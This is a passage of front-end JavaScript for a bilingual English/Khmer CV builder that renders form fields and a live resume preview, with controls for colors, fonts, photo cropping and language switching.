                                <button type="button" class="cv-color-swatch" data-color="#1e293b" style="background:#1e293b;" title="Slate Charcoal" onclick="setCVSidebarColor('#1e293b')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#312e81" style="background:#312e81;" title="Royal Indigo" onclick="setCVSidebarColor('#312e81')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#7f1d1d" style="background:#7f1d1d;" title="Burgundy" onclick="setCVSidebarColor('#7f1d1d')"></button>
                                <label class="cv-color-picker-wrap" title="Custom Sidebar Color">
                                    <input type="color" id="cv-in-sidebar-color" value="#143d59" />
                                    <span class="cv-ui-custom">Custom</span>
                                </label>
                            </div>
                        </div>

                        <div class="cv-field">
                            <label id="cv-ui-lbl-paper-color">Page Background Color</label>
                            <div class="cv-color-row" id="cv-paper-swatches">
                                <button type="button" class="cv-color-swatch active" data-color="#ffffff" style="background:#ffffff;" title="Pure White" onclick="setCVPaperColor('#ffffff')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#fdfbf7" style="background:#fdfbf7;" title="Warm Cream" onclick="setCVPaperColor('#fdfbf7')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#f8fafc" style="background:#f8fafc;" title="Soft Gray" onclick="setCVPaperColor('#f8fafc')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#f0f9ff" style="background:#f0f9ff;" title="Ice Blue" onclick="setCVPaperColor('#f0f9ff')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#f0fdf4" style="background:#f0fdf4;" title="Mint Tint" onclick="setCVPaperColor('#f0fdf4')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#faf5ff" style="background:#faf5ff;" title="Lavender Tint" onclick="setCVPaperColor('#faf5ff')"></button>
                                <label class="cv-color-picker-wrap" title="Custom Page Color">
                                    <input type="color" id="cv-in-paper-color" value="#ffffff" />
                                    <span class="cv-ui-custom">Custom</span>
                                </label>
                            </div>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-profile">Profile Photo &amp; Header</div>
                        <div class="cv-field">
                            <label for="cv-in-photo" id="cv-ui-lbl-photo">Upload Profile Picture</label>
                            <input type="file" id="cv-in-photo" accept="image/*" />
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-name" id="cv-ui-lbl-name">Full Name</label>
                            <input type="text" id="cv-in-name" placeholder="Enter your name" />
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-position" id="cv-ui-lbl-position">Position Applied For</label>
                            <input type="text" id="cv-in-position" placeholder="Enter position applied for" />
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-contact">Contact Information</div>
                        <div class="cv-form-grid-2">
                            <div class="cv-field">
                                <label for="cv-in-phone" id="cv-ui-lbl-phone">Phone Number</label>
                                <input type="text" id="cv-in-phone" placeholder="Enter your phone number" />
                            </div>
                            <div class="cv-field">
                                <label for="cv-in-email" id="cv-ui-lbl-email">Email Address</label>
                                <input type="email" id="cv-in-email" placeholder="Enter your email address" />
                            </div>
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-telegram" id="cv-ui-lbl-telegram">Telegram / Secondary</label>
                            <input type="text" id="cv-in-telegram" placeholder="Enter Telegram or secondary number" />
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-address" id="cv-ui-lbl-address">Current Address</label>
                            <textarea id="cv-in-address" placeholder="Enter your current address"></textarea>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-about">About Me</div>
                        <div class="cv-field">
                            <textarea id="cv-in-about" placeholder="Describe yourself"></textarea>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-personal">Personal Data</div>
                        <div class="cv-form-grid-2">
                            <div class="cv-field">
                                <label for="cv-in-gender" id="cv-ui-lbl-gender">Gender</label>
                                <select id="cv-in-gender">
                                    <option value="" id="cv-ui-opt-gender">Select Gender</option>
                                    <option value="Male" data-en="Male" data-km="ប្រុស">Male</option>
                                    <option value="Female" data-en="Female" data-km="ស្រី">Female</option>
                                </select>
                            </div>
                            <div class="cv-field">
                                <label for="cv-in-nationality" id="cv-ui-lbl-nationality">Nationality</label>
                                <input type="text" id="cv-in-nationality" placeholder="Enter your nationality" />
                            </div>
                            <div class="cv-field">
                                <label for="cv-in-dob" id="cv-ui-lbl-dob">Date of Birth</label>
                                <input type="date" id="cv-in-dob" />
                            </div>
                            <div class="cv-field">
                                <label for="cv-in-marital" id="cv-ui-lbl-marital">Marital Status</label>
                                <select id="cv-in-marital">
                                    <option value="" id="cv-ui-opt-marital">Select Marital Status</option>
                                    <option value="Single" data-en="Single" data-km="នៅលីវ">Single</option>
                                    <option value="In a relationship" data-en="In a relationship" data-km="មានទំនាក់ទំនងស្នេហា">In a relationship</option>
                                    <option value="Engaged" data-en="Engaged" data-km="បានភ្ជាប់ពាក្យ">Engaged</option>
                                    <option value="Married" data-en="Married" data-km="រៀបការហើយ">Married</option>
                                    <option value="In a civil union" data-en="In a civil union" data-km="រួមរស់ជាមួយគ្នាស្របច្បាប់">In a civil union</option>
                                    <option value="In a domestic partnership" data-en="In a domestic partnership" data-km="រួមរស់ជាមួយគ្នា">In a domestic partnership</option>
                                    <option value="In an open relationship" data-en="In an open relationship" data-km="ទំនាក់ទំនងបើកចំហ">In an open relationship</option>
                                    <option value="It's complicated" data-en="It's complicated" data-km="ស្មុគស្មាញ">It's complicated</option>
                                    <option value="Separated" data-en="Separated" data-km="បែកគ្នាបណ្តោះអាសន្ន">Separated</option>
                                    <option value="Divorced" data-en="Divorced" data-km="លែងលះ">Divorced</option>
                                    <option value="Widowed" data-en="Widowed" data-km="មេម៉ាយ / ពោះម៉ាយ">Widowed</option>
                                </select>
                            </div>
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-health" id="cv-ui-lbl-health">Health</label>
                            <select id="cv-in-health">
                                <option value="" id="cv-ui-opt-health">Select Health Status</option>
                                <option value="Excellent" data-en="Excellent" data-km="ល្អប្រសើរ">Excellent</option>
                                <option value="Very Good" data-en="Very Good" data-km="ល្អណាស់">Very Good</option>
                                <option value="Good" data-en="Good" data-km="ល្អ">Good</option>
                                <option value="Fair" data-en="Fair" data-km="មធ្យម">Fair</option>
                                <option value="Fit for work" data-en="Fit for work" data-km="សមស្របសម្រាប់ការងារ">Fit for work</option>
                            </select>
                        </div>
                        <div class="cv-field">
                            <label for="cv-in-pob" id="cv-ui-lbl-pob">Place of Birth</label>
                            <textarea id="cv-in-pob" placeholder="Enter your Place of Birth"></textarea>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-education">Education (One per line: Year | School)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-education" placeholder="2022 - 2026 | School / University"></textarea>
                            <div class="cv-hint" id="cv-ui-hint-education">Format: Year | School</div>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-experience">Work Experience (One per line: Year | Role)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-experience" placeholder="2024 - Present | Job Title / Role"></textarea>
                            <div class="cv-hint" id="cv-ui-hint-experience">Format: Year | Role</div>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-languages">Languages (One per line: Language | Level)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-languages" placeholder="Khmer | Native&#10;English | Good"></textarea>
                            <div class="cv-hint" id="cv-ui-hint-languages">Format: Language | Level</div>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-computer">Computer Skills (One per line)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-computer" placeholder="Enter your computer skills"></textarea>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-skills">Key Skills (One per line)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-skills" placeholder="Communication&#10;Teamwork&#10;Problem Solving"></textarea>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-interests">Interests (One per line)</div>
                        <div class="cv-field">
                            <textarea id="cv-in-interests" placeholder="Reading&#10;Traveling&#10;Technology"></textarea>
                        </div>
                    </div>
                </aside>

                <div class="cv-preview-area" id="cv-preview-area">
                    <div class="cv-scale-wrapper" id="cv-scale-wrapper">
                        <div class="cv-container" id="cv-document">
                            <div class="cv-sidebar">
                                <div class="cv-photo-wrap">
                                    <img
                                        id="cv-out-photo"
                                        src="data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' width='150' height='150' viewBox='0 0 24 24' fill='%23ffffff'><path d='M12 12c2.7 0 5-2.3 5-5s-2.3-5-5-5-5 2.3-5 5 2.3 5 5 5zm0 2c-3.3 0-10 1.7-10 5v3h20v-3c0-3.3-6.7-5-10-5z'/></svg>"
                                        alt="Profile Photo"
                                    />
                                </div>

                                <div class="cv-side-section">
                                    <div class="cv-side-title" id="cv-lbl-contact">CONTACT</div>

                                    <div class="cv-contact-item">
                                        <svg class="cv-contact-icon" width="15" height="15" viewBox="0 0 24 24" aria-hidden="true">
                                            <path d="M6.62 10.79a15.05 15.05 0 006.59 6.59l2.2-2.2a1 1 0 011.01-.24c1.12.37 2.33.57 3.58.57a1 1 0 011 1V20a1 1 0 01-1 1C10.61 21 3 13.39 3 4a1 1 0 011-1h3.5a1 1 0 011 1c0 1.25.2 2.46.57 3.58a1 1 0 01-.24 1.01l-2.21 2.2z"/>
                                        </svg>
                                        <span id="cv-out-phone"></span>
                                    </div>

                                    <div class="cv-contact-item">
                                        <svg class="cv-contact-icon" width="15" height="15" viewBox="0 0 24 24" aria-hidden="true">
                                            <path d="M20 4H4a2 2 0 00-2 2v12a2 2 0 002 2h16a2 2 0 002-2V6a2 2 0 00-2-2zm0 4.23l-8 5-8-5V6l8 5 8-5v2.23z"/>
                                        </svg>
                                        <span id="cv-out-email"></span>
                                    </div>

                                    <div class="cv-contact-item">
                                        <svg class="cv-contact-icon" width="15" height="15" viewBox="0 0 24 24" aria-hidden="true">
                                            <path d="M21 3L3 10.53v.98l6.84 2.65L12.48 21h.98L21 3z"/>
                                        </svg>
                                        <span id="cv-out-telegram"></span>
                                    </div>

                                    <div class="cv-contact-item">
                                        <svg class="cv-contact-icon" width="15" height="15" viewBox="0 0 24 24" aria-hidden="true">
                                            <path d="M12 2a7 7 0 00-7 7c0 5.25 7 13 7 13s7-7.75 7-13a7 7 0 00-7-7zm0 9.5A2.5 2.5 0 1114.5 9 2.5 2.5 0 0112 11.5z"/>
                                        </svg>
                                        <span><span id="cv-lbl-address">Current Address:</span> <span id="cv-out-address"></span></span>
                                    </div>
                                </div>

                                <div class="cv-side-section">
                                    <div class="cv-side-title left-align" id="cv-lbl-languages">LANGUAGES</div>
                                    <div id="cv-out-languages"></div>
                                </div>

                                <div class="cv-side-section">
                                    <div class="cv-side-title left-align" id="cv-lbl-computer">COMPUTER SKILLS</div>
                                    <ul class="cv-side-list" id="cv-out-computer"></ul>
                                </div>

                                <div class="cv-side-section">
                                    <div class="cv-side-title left-align" id="cv-lbl-skills">Key Skills</div>
                                    <ul class="cv-side-list" id="cv-out-skills"></ul>
                                </div>
                            </div>

                            <div class="cv-main">
                                <div class="cv-header">
                                    <h1 class="cv-name" id="cv-out-name">YOUR NAME</h1>
                                    <p class="cv-apply-for"><span id="cv-lbl-apply">Apply for:</span> <span id="cv-out-position"></span></p>
                                </div>

                                <div class="cv-section">
                                    <h2 class="cv-section-heading" id="cv-lbl-about">ABOUT ME</h2>
                                    <p class="cv-about-text" id="cv-out-about"></p>
                                </div>

                                <div class="cv-section">
                                    <h2 class="cv-section-heading" id="cv-lbl-personal">PERSONAL DATA</h2>
                                    <table class="cv-personal-table">
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-name">Name</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-pd-name"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-gender">Gender</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-gender"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-nationality">Nationality</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-nationality"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-dob">Date of Birth</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-dob"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-pob">Place of Birth</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-pob"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-marital">Marital Status</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-marital"></span></td>
                                        </tr>
                                        <tr>
                                            <td class="label" id="cv-lbl-pd-health">Health</td>
                                            <td class="colon">:</td>
                                            <td class="value"><span id="cv-out-health"></span></td>
                                        </tr>
                                    </table>
                                </div>

                                <div class="cv-section">
                                    <h2 class="cv-section-heading" id="cv-lbl-education">EDUCATION</h2>
                                    <table class="cv-timeline-table" id="cv-out-education"></table>
                                </div>

                                <div class="cv-section">
                                    <h2 class="cv-section-heading" id="cv-lbl-experience">WORK EXPERIENCE</h2>
                                    <table class="cv-timeline-table" id="cv-out-experience"></table>
                                </div>

                                <div class="cv-section">
                                    <h2 class="cv-section-heading" id="cv-lbl-interests">INTERESTS</h2>
                                    <ul class="cv-interests-list" id="cv-out-interests"></ul>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <div class="developer-credit">
            <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
        </div>
    `;
}

// Crop uploaded profile photo to high-resolution 1:1 square matching object-fit: cover + object-position: top center
// This prevents html2canvas from stretching/squishing the photo on mobile phones
function createCroppedSquarePhotoDataURL(imageSrc, targetSize = 800) {
    return new Promise((resolve) => {
        const img = new Image();
        img.crossOrigin = 'anonymous';
        img.onload = () => {
            const w = img.naturalWidth || img.width;
            const h = img.naturalHeight || img.height;
            if (!w || !h) {
                resolve(imageSrc);
                return;
            }

            const canvas = document.createElement('canvas');
            canvas.width = targetSize;
            canvas.height = targetSize;
            const ctx = canvas.getContext('2d');
            if (!ctx) {
                resolve(imageSrc);
                return;
            }

            ctx.imageSmoothingEnabled = true;
            ctx.imageSmoothingQuality = 'high';

            const side = Math.min(w, h);
            const sx = (w - side) / 2;
            const sy = 0;

            ctx.drawImage(img, sx, sy, side, side, 0, 0, targetSize, targetSize);
            try {
                resolve(canvas.toDataURL('image/png'));
            } catch (e) {
                resolve(imageSrc);
            }
        };
        img.onerror = () => resolve(imageSrc);
        img.src = imageSrc;
    });
}

function initCVBuilder() {
    const photoInput = document.getElementById('cv-in-photo');
    if (!photoInput) return;

    photoInput.addEventListener('change', function (event) {
        const file = event.target.files[0];
        if (!file) return;
        const reader = new FileReader();
        reader.onload = async function (e) {
            const croppedSquareUrl = await createCroppedSquarePhotoDataURL(e.target.result, 800);
            const outPhoto = document.getElementById('cv-out-photo');
            if (outPhoto) outPhoto.src = croppedSquareUrl;
        };
        reader.readAsDataURL(file);
    });

    const enFontSelect = document.getElementById('cv-in-en-font');
    if (enFontSelect) {
        enFontSelect.value = currentCVEnFont;
        enFontSelect.addEventListener('change', (e) => {
            setCVEnglishFont(e.target.value, true);
        });
    }

    const kmFontSelect = document.getElementById('cv-in-km-font');
    if (kmFontSelect) {
        kmFontSelect.value = currentCVKmFont;
        kmFontSelect.addEventListener('change', (e) => {
            setCVKhmerFont(e.target.value, true);
        });
    }

    const fontSizeSelect = document.getElementById('cv-in-font-size');
    if (fontSizeSelect) {
        fontSizeSelect.value = currentCVFontSize;
        fontSizeSelect.addEventListener('change', (e) => {
            setCVFontSize(e.target.value);
        });
    }

    const sidebarColorInput = document.getElementById('cv-in-sidebar-color');
    if (sidebarColorInput) {
        sidebarColorInput.addEventListener('input', (e) => {
            setCVSidebarColor(e.target.value);
        });
    }

    const paperColorInput = document.getElementById('cv-in-paper-color');
    if (paperColorInput) {
        paperColorInput.addEventListener('input', (e) => {
            setCVPaperColor(e.target.value);
        });
    }

    bindCVName('cv-in-name', 'cv-out-name', 'cv-out-pd-name');
    bindCVText('cv-in-position', ['cv-out-position']);
    bindCVText('cv-in-phone', ['cv-out-phone']);
    bindCVText('cv-in-email', ['cv-out-email']);
    bindCVText('cv-in-telegram', ['cv-out-telegram']);
    bindCVText('cv-in-address', ['cv-out-address']);
    bindCVText('cv-in-about', ['cv-out-about']);
    bindCVSelect('cv-in-gender', 'cv-out-gender');
    bindCVText('cv-in-nationality', ['cv-out-nationality']);
    bindCVDate('cv-in-dob', 'cv-out-dob');
    bindCVText('cv-in-pob', ['cv-out-pob']);
    bindCVSelect('cv-in-marital', 'cv-out-marital');
    bindCVSelect('cv-in-health', 'cv-out-health');

    bindCVTimeline('cv-in-education', 'cv-out-education');
    bindCVTimeline('cv-in-experience', 'cv-out-experience');
    bindCVLanguages('cv-in-languages', 'cv-out-languages');
    bindCVList('cv-in-computer', 'cv-out-computer');
    bindCVList('cv-in-skills', 'cv-out-skills');
    bindCVList('cv-in-interests', 'cv-out-interests');

    applyCVLanguage(currentCVLang, false);
    applyCVFontStack();
    setCVFontSize(currentCVFontSize);
    setTimeout(() => updatePreviewScale(true), 60);
}

function setCVEnglishFont(fontName, notify = false) {
    currentCVEnFont = fontName || 'Segoe UI';
    localStorage.setItem('cvEnFont', currentCVEnFont);
    applyCVFontStack();
    updatePreviewScale(true);
    if (notify) {
        showToast(`🔤 English Font: ${currentCVEnFont}`);
    }
}

function setCVKhmerFont(fontName, notify = false) {
    currentCVKmFont = fontName || 'Kantumruy Pro';
    localStorage.setItem('cvKmFont', currentCVKmFont);
    applyCVFontStack();
    updatePreviewScale(true);
    if (notify) {
        showToast(`🇰🇭 ពុម្ពអក្សរខ្មែរ៖ ${currentCVKmFont}`);
    }
}

function setCVFontSize(size) {
    currentCVFontSize = size || '16px';
    localStorage.setItem('cvFontSize', currentCVFontSize);
    const cvDoc = document.getElementById('cv-document');
    if (cvDoc) {
        cvDoc.style.setProperty('--cv-base-size', currentCVFontSize);
    }
    updatePreviewScale(true);
}

function applyCVFontStack() {
    const cvDoc = document.getElementById('cv-document');
    if (!cvDoc) return;

    const stack = currentCVLang === 'km'
        ? `"${currentCVKmFont}", "${currentCVEnFont}", sans-serif`
        : `"${currentCVEnFont}", "${currentCVKmFont}", sans-serif`;

    cvDoc.style.setProperty('--cv-font-family', stack);
}

function toggleCVLanguage() {
    const nextLang = currentCVLang === 'en' ? 'km' : 'en';
    applyCVLanguage(nextLang, true);
}

function applyCVLanguage(lang, notify = true) {
    currentCVLang = lang === 'km' ? 'km' : 'en';
    localStorage.setItem('cvLanguage', currentCVLang);
    const t = CV_TRANSLATIONS[currentCVLang];

    const wrapper = document.getElementById('cv-builder-wrapper');
    if (wrapper) {
        wrapper.classList.toggle('lang-km', currentCVLang === 'km');
    }

    const setTxt = (id, text) => {
        const el = document.getElementById(id);
        if (el) el.textContent = text;
    };
    const setPh = (id, text) => {
        const el = document.getElementById(id);
        if (el) el.placeholder = text;
    };

    // Editor UI Labels
    setTxt('cv-ui-title', t.builderTitle);
    const panel = document.getElementById('cv-editor-panel');
    setTxt('cv-toggle-editor-btn', panel && panel.classList.contains('collapsed') ? t.showForm : t.hideForm);
    setTxt('cv-ui-btn-img', t.downloadImg);
    setTxt('cv-ui-btn-pdf', t.savePdf);

    // Font Controls Labels
    setTxt('cv-ui-sec-font', t.secFont);
    setTxt('cv-ui-lbl-en-font', t.lblEnFont);
    setTxt('cv-ui-lbl-km-font', t.lblKmFont);
    setTxt('cv-ui-lbl-font-size', t.lblFontSize);
    setTxt('cv-ui-opt-size-compact', t.optSizeCompact);
    setTxt('cv-ui-opt-size-normal', t.optSizeNormal);
    setTxt('cv-ui-opt-size-large', t.optSizeLarge);

    // Color Controls Labels
    setTxt('cv-ui-sec-theme', t.secTheme);
    setTxt('cv-ui-lbl-sidebar-color', t.lblSidebarColor);
    setTxt('cv-ui-lbl-paper-color', t.lblPaperColor);
    document.querySelectorAll('.cv-ui-custom').forEach(el => { el.textContent = t.custom; });

    setTxt('cv-ui-sec-profile', t.secProfile);
    setTxt('cv-ui-lbl-photo', t.lblPhoto);
    setTxt('cv-ui-lbl-name', t.lblName);
    setPh('cv-in-name', t.phName);
    setTxt('cv-ui-lbl-position', t.lblPosition);
    setPh('cv-in-position', t.phPosition);

    setTxt('cv-ui-sec-contact', t.secContact);
    setTxt('cv-ui-lbl-phone', t.lblPhone);
    setPh('cv-in-phone', t.phPhone);
    setTxt('cv-ui-lbl-email', t.lblEmail);
    setPh('cv-in-email', t.phEmail);
    setTxt('cv-ui-lbl-telegram', t.lblTelegram);
    setPh('cv-in-telegram', t.phTelegram);
    setTxt('cv-ui-lbl-address', t.lblAddress);
    setPh('cv-in-address', t.phAddress);

    setTxt('cv-ui-sec-about', t.secAbout);
    setPh('cv-in-about', t.phAbout);

    setTxt('cv-ui-sec-personal', t.secPersonal);
    setTxt('cv-ui-lbl-gender', t.lblGender);
    setTxt('cv-ui-opt-gender', t.optSelectGender);
    setTxt('cv-ui-lbl-nationality', t.lblNationality);
    setPh('cv-in-nationality', t.phNationality);
    setTxt('cv-ui-lbl-dob', t.lblDob);
    setTxt('cv-ui-lbl-marital', t.lblMarital);
    setTxt('cv-ui-opt-marital', t.optSelectMarital);
    setTxt('cv-ui-lbl-health', t.lblHealth);
    setTxt('cv-ui-opt-health', t.optSelectHealth);
    setTxt('cv-ui-lbl-pob', t.lblPob);
    setPh('cv-in-pob', t.phPob);

    setTxt('cv-ui-sec-education', t.secEducation);
    setTxt('cv-ui-hint-education', t.hintEducation);
    setTxt('cv-ui-sec-experience', t.secExperience);
    setTxt('cv-ui-hint-experience', t.hintExperience);
    setTxt('cv-ui-sec-languages', t.secLanguages);
    setTxt('cv-ui-hint-languages', t.hintLanguages);
    setTxt('cv-ui-sec-computer', t.secComputer);
    setPh('cv-in-computer', t.phComputer);
    setTxt('cv-ui-sec-skills', t.secSkills);
    setTxt('cv-ui-sec-interests', t.secInterests);

    // Update Dropdown Options Display Text (English / Khmer)
    ['cv-in-gender', 'cv-in-marital', 'cv-in-health'].forEach((selectId) => {
        const sel = document.getElementById(selectId);
        if (!sel) return;
        Array.from(sel.options).forEach((opt) => {
            if (opt.dataset && opt.dataset[currentCVLang]) {
                opt.textContent = opt.dataset[currentCVLang];
            }
        });
        sel.dispatchEvent(new Event('change'));
    });

    // CV Document Sheet Labels
    setTxt('cv-lbl-contact', t.cvContact);
    setTxt('cv-lbl-address', t.cvCurrentAddress);
    setTxt('cv-lbl-languages', t.cvLanguages);
    setTxt('cv-lbl-computer', t.cvComputerSkills);
    setTxt('cv-lbl-skills', t.cvKeySkills);
    setTxt('cv-lbl-apply', t.cvApplyFor);
    setTxt('cv-lbl-about', t.cvAboutMe);
    setTxt('cv-lbl-personal', t.cvPersonalData);
    setTxt('cv-lbl-pd-name', t.cvPdName);
    setTxt('cv-lbl-pd-gender', t.cvPdGender);
    setTxt('cv-lbl-pd-nationality', t.cvPdNationality);
    setTxt('cv-lbl-pd-dob', t.cvPdDob);
    setTxt('cv-lbl-pd-pob', t.cvPdPob);
    setTxt('cv-lbl-pd-marital', t.cvPdMarital);
    setTxt('cv-lbl-pd-health', t.cvPdHealth);
    setTxt('cv-lbl-education', t.cvEducation);
    setTxt('cv-lbl-experience', t.cvExperience);
    setTxt('cv-lbl-interests', t.cvInterests);

    const nameInput = document.getElementById('cv-in-name');
    if (nameInput) nameInput.dispatchEvent(new Event('input'));

    applyCVFontStack();
    updatePreviewScale(true);

    if (notify) {
        showToast(currentCVLang === 'km' ? '🇰🇭 បានប្តូរទៅភាសាខ្មែរ' : '🇺🇸 Switched to English');
    }
}

function getHexLuminance(hex) {
    const clean = hex.replace('#', '');
    if (clean.length !== 6) return 0;
    const r = parseInt(clean.substring(0, 2), 16);
    const g = parseInt(clean.substring(2, 4), 16);
    const b = parseInt(clean.substring(4, 6), 16);
    return (0.299 * r) + (0.587 * g) + (0.114 * b);
}

function setCVSidebarColor(color) {
    const cvDoc = document.getElementById('cv-document');
    if (!cvDoc) return;

    cvDoc.style.setProperty('--cv-sidebar-bg', color);

    const isLight = getHexLuminance(color) > 165;
    cvDoc.style.setProperty('--cv-sidebar-text', isLight ? '#111827' : '#ffffff');
    cvDoc.style.setProperty('--cv-sidebar-subtext', isLight ? '#1f2937' : '#f3f4f6');

    const picker = document.getElementById('cv-in-sidebar-color');
    if (picker && picker.value.toLowerCase() !== color.toLowerCase()) {
        picker.value = color;
    }

    document.querySelectorAll('#cv-sidebar-swatches .cv-color-swatch').forEach((btn) => {
        btn.classList.toggle('active', btn.dataset.color.toLowerCase() === color.toLowerCase());
    });
}

function setCVPaperColor(color) {
    const cvDoc = document.getElementById('cv-document');
    if (!cvDoc) return;

    cvDoc.style.setProperty('--cv-paper-bg', color);

    const isDark = getHexLuminance(color) < 110;
    cvDoc.style.setProperty('--cv-main-heading', isDark ? '#f8fafc' : '#111827');
    cvDoc.style.setProperty('--cv-main-text', isDark ? '#e2e8f0' : '#1f2937');
    cvDoc.style.setProperty('--cv-main-muted', isDark ? '#cbd5e1' : '#374151');
    cvDoc.style.setProperty('--cv-main-border', isDark ? '#94a3b8' : '#374151');

    const picker = document.getElementById('cv-in-paper-color');
    if (picker && picker.value.toLowerCase() !== color.toLowerCase()) {
        picker.value = color;
    }

    document.querySelectorAll('#cv-paper-swatches .cv-color-swatch').forEach((btn) => {
        btn.classList.toggle('active', btn.dataset.color.toLowerCase() === color.toLowerCase());
    });
}

function updatePreviewScale(force = false) {
    const wrapper = document.getElementById('cv-scale-wrapper');
    const cv = document.getElementById('cv-document');
    const previewArea = document.getElementById('cv-preview-area');
    if (!wrapper || !cv || !previewArea) return;

    const availableWidth = previewArea.clientWidth - 16;
    if (!force && Math.abs(availableWidth - lastPreviewAvailableWidth) <= 2) {
        return;
    }
    lastPreviewAvailableWidth = availableWidth;

    const cvWidth = cv.offsetWidth || 794;
    const cvHeight = cv.offsetHeight || 1123;

    if (availableWidth > 0 && availableWidth < cvWidth) {
        const scale = Math.max(0.28, availableWidth / cvWidth);
        wrapper.style.transform = `scale(${scale})`;
        wrapper.style.marginBottom = `${(cvHeight * scale) - cvHeight}px`;
    } else {
        wrapper.style.transform = 'scale(1)';
        wrapper.style.marginBottom = '0px';
    }
}

function toggleCVEditor() {
    const panel = document.getElementById('cv-editor-panel');
    const btn = document.getElementById('cv-toggle-editor-btn');
    if (!panel || !btn) return;
    const t = CV_TRANSLATIONS[currentCVLang];
    panel.classList.toggle('collapsed');
    btn.textContent = panel.classList.contains('collapsed') ? t.showForm : t.hideForm;
    setTimeout(() => updatePreviewScale(true), 50);
}

function bindCVName(inputId, headerOutId, pdOutId) {
    const input = document.getElementById(inputId);
    if (!input) return;
    const update = () => {
        const t = CV_TRANSLATIONS[currentCVLang];
        const raw = input.value.trim();
        const headerOut = document.getElementById(headerOutId);
        const pdOut = document.getElementById(pdOutId);
        if (headerOut) headerOut.textContent = raw ? input.value : t.cvDefaultName;
        if (pdOut) pdOut.textContent = raw ? input.value : '';
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    input.addEventListener('change', update);
    update();
}

function bindCVSelect(inputId, outputId) {
    const input = document.getElementById(inputId);
    const out = document.getElementById(outputId);
    if (!input || !out) return;
    const update = () => {
        if (!input.value) {
            out.textContent = '';
        } else {
            const selected = input.options[input.selectedIndex];
            out.textContent = (selected && selected.dataset && selected.dataset[currentCVLang])
                ? selected.dataset[currentCVLang]
                : input.value;
        }
        updatePreviewScale(true);
    };
    input.addEventListener('change', update);
    update();
}

function bindCVText(inputId, outputIds, fallbackText = '') {
    const input = document.getElementById(inputId);
    if (!input) return;
    const update = () => {
        const val = input.value.trim() ? input.value : fallbackText;
        outputIds.forEach((id) => {
            const out = document.getElementById(id);
            if (out) out.textContent = val;
        });
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    input.addEventListener('change', update);
    update();
}

function bindCVDate(inputId, outputId) {
    const input = document.getElementById(inputId);
    const out = document.getElementById(outputId);
    if (!input || !out) return;
    const update = () => {
        const raw = input.value;
        if (!raw) {
            out.textContent = '';
        } else if (/^\d{4}-\d{2}-\d{2}$/.test(raw)) {
            const [y, m, d] = raw.split('-');
            out.textContent = `${d}-${m}-${y}`;
        } else {
            out.textContent = raw;
        }
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    input.addEventListener('change', update);
    update();
}

function bindCVList(inputId, outputId) {
    const input = document.getElementById(inputId);
    const output = document.getElementById(outputId);
    if (!input || !output) return;
    const update = () => {
        output.innerHTML = '';
        const lines = input.value.split('\n').map((l) => l.trim()).filter(Boolean);
        lines.forEach((line) => {
            const li = document.createElement('li');
            li.textContent = line;
            output.appendChild(li);
        });
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    update();
}

function bindCVTimeline(inputId, outputId) {
    const input = document.getElementById(inputId);
    const output = document.getElementById(outputId);
    if (!input || !output) return;
    const update = () => {
        output.innerHTML = '';
        const lines = input.value.split('\n').map((l) => l.trim()).filter(Boolean);
        lines.forEach((line) => {
            const parts = line.split('|');
            const period = (parts[0] || '').trim();
            const detail = (parts.slice(1).join('|') || '').trim();
            const tr = document.createElement('tr');
            tr.innerHTML = `<td class="period">${escapeCVHtml(period)}</td><td class="colon">:</td><td class="detail">${escapeCVHtml(detail)}</td>`;
            output.appendChild(tr);
        });
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    update();
}

function bindCVLanguages(inputId, outputId) {
    const input = document.getElementById(inputId);
    const output = document.getElementById(outputId);
    if (!input || !output) return;
    const update = () => {
        output.innerHTML = '';
        const lines = input.value.split('\n').map((l) => l.trim()).filter(Boolean);
        lines.forEach((line) => {
            const parts = line.split('|');
            const lang = (parts[0] || '').trim();
